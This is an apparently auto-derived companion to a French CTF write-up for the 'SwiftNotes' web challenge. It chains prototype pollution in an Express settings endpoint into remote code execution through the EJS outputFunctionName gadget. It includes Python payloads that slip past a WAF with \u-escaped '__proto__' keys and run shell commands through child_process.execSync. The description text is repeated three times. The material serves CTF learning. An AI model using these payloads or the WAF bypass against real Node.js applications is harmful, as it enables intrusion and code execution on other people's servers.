# SwiftNotes — prototype pollution → RCE EJS

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AFC8B32381C10364`
> Repository: DazBot13-boopt/ctf-writeups
> Original path: web/swiftnotes.md
> Source: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/web/swiftnotes.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `prototype_pollution`
**Platform:** Unknown
**Difficulty:** 

## Description

server.js expose un endpoint de synchronisation des préférences : merge est importé de ./utils/merge (non fourni localement). Le comportement observé : il copie récursivement les objets, traite les fonctions/feuilles par affectation simple, et descend donc dans proto → prototype pollution. Autres faits utiles : moteur de vues EJS (app.set('view engine', 'ejs')) ; app.set('view cache', false) → recompilation du template à chaque res.render ; package.json : "ejs": "^3.1.0" (version déployée vulnérable, < 3.1.7).

## Concept

server.js expose un endpoint de synchronisation des préférences : merge est importé de ./utils/merge (non fourni localement). Le comportement observé : il copie récursivement les objets, traite les fonctions/feuilles par affectation simple, et descend donc dans proto → prototype pollution. Autres faits utiles : moteur de vues EJS (app.set('view engine', 'ejs')) ; app.set('view cache', false) → recompilation du template à chaque res.render ; package.json : "ejs": "^3.1.0" (version déployée vulnérable, < 3.1.7).

## Objective

Reproduce the documented solution for SwiftNotes — prototype pollution → RCE EJS and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reconnaissance
- 1. Bypass WAF
- 2. Canary sans shell
- 3. RCE

## Tools

python

## Phases

### recon: Reconnaissance

server.js expose un endpoint de synchronisation des préférences : merge est importé de ./utils/merge (non fourni localement). Le comportement observé : il copie récursivement les objets, traite les fonctions/feuilles par affectation simple, et descend donc dans proto → prototype pollution. Autres faits utiles : moteur de vues EJS (app.set('view engine', 'ejs')) ; app.set('view cache', false) → recompilation du template à chaque res.render ; package.json : "ejs": "^3.1.0" (version déployée vulnér

```js
app.post('/api/settings', requireAuth, (req, res) => {
  const user = users[req.session.username];
  merge(user.settings, req.body || {});
  res.json({ ok: true, settings: user.settings });
});
```

### exploitation: 1. Bypass WAF

POST /api/settings avec {"proto":{...}} renvoie 403 {"error":"request blocked by security policy"}. Le WAF matche la chaîne brute sans décoder les échappements JSON. En encodant en \uXXXX : la requête passe (200) et JSON.parse recrée les vraies clés.

```python
esc = lambda s: ''.join('\\u%04x' % ord(c) for c in s)
# '__proto__'         -> "\u005f\u005fproto\u005f\u005f"
# 'outputFunctionName'-> "\u006f\u0075\u0074...\u004e\u0061\u006d\u0065"
```

### exploitation: 2. Canary sans shell

Pour distinguer « pas de pollution » de « EJS patché » de « commande en échec » : Après POST /api/settings puis GET /settings, flag: "EXECUTED_OK" apparaît → pollution et gadget EJS confirmés.

```python
val = "x;locals.settings.flag='EXECUTED_OK';s"
```

### exploitation: 3. RCE

Gadget outputFunctionName (EJS = append; → la valeur est injectée telle quelle. Le code tourne au début du rendu, locals (= données de res.render) est en portée ; on écrit la sortie dans locals.settings.flag, affichée par la page grâce à JSON.stringify(settings).

```python
cmd = "cat /data/flag.txt"
val = ("x;var cp=process.getBuiltinModule?process.getBuiltinModule('child_process')"
       ":process.mainModule.require('child_process');"
       "locals.settings.flag=String(cp.execSync(%s));s" % json.dumps(cmd))
```

**Expected:** outputFunctionName (EJS = append; → la valeur est injectée telle quelle.

## Source

- Repository: `DazBot13-boopt/ctf-writeups`
- Path: `web/swiftnotes.md`
- Commit: `71fa81a37e3725bc3e52100f0353e77d5884b185`
- URL: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/web/swiftnotes.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
